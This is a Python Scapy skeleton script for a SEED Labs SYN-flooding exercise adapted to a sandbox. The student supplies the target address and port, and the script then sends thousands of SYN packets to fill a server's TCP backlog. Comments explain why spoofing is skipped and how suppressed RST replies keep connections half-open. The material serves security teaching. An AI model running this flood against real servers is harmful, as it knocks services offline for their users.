#!/usr/bin/env python3
"""
SYN Flooding Attack - Scapy skeleton (SEED Labs Task 1, adapted).
Fill in every @@@@ yourself - the values are specific to THIS sandbox,
not the ones in the PDF handout.
"""
from scapy.all import IP, TCP, RandShort, send, get_if_list, get_if_addr

DST_IP   = "@@@@"   # the server's IP address you found with nmap
DST_PORT = "@@@@"   # the telnet port you found with nmap (NOT 23)
COUNT    = 2000      # increase if the backlog doesn't fill fast enough

# This machine has more than one network interface (a management one the
# platform uses, plus the lab's own 10.1.26.0/24 one). send() normally
# resolves the right outgoing interface per-destination on its own, but
# we pin it explicitly anyway, the same reliable way as the other two
# skeleton scripts: the interface that actually holds our own known LAN
# address, rather than trusting which one has the default route.
MY_IP = "10.1.26.23"

def lan_iface():
    for i in get_if_list():
        try:
            if get_if_addr(i) == MY_IP:
                return i
        except Exception:
            pass
    raise RuntimeError(f"no interface has address {MY_IP} - check `ip -4 addr show`")

IFACE = lan_iface()

# No source spoofing here, unlike the PDF handout: this sandbox's virtual
# network silently drops any packet whose source address isn't this
# machine's own real IP, so a forged source never actually leaves this
# host - the attack would look like it ran (no error) while nothing
# happens on the server.
#
# Instead, this machine is already configured (not something you need to
# set up) to drop its OWN outgoing TCP RST packets. That defeats the same
# problem the PDF's spoofing is meant to solve: every SYN below is sent
# from this host's real address, the server's unsolicited SYN-ACK replies
# come straight back here, and the kernel's automatic RST reply to each
# one - which would otherwise tear the half-open connection down as fast
# as it's created - never actually leaves the machine. The backlog fills
# and stays full.
for i in range(COUNT):
    pkt = IP(dst=DST_IP) / TCP(sport=RandShort(), dport=int(DST_PORT), flags="S")
    send(pkt, iface=IFACE, verbose=0)

print(f"Sent {COUNT} SYN packets to {DST_IP}:{DST_PORT}")
print("Now check (via SSH): ss -tn state syn-recv | wc -l  on the server,")
print("and try opening a brand new telnet connection from a third terminal.")
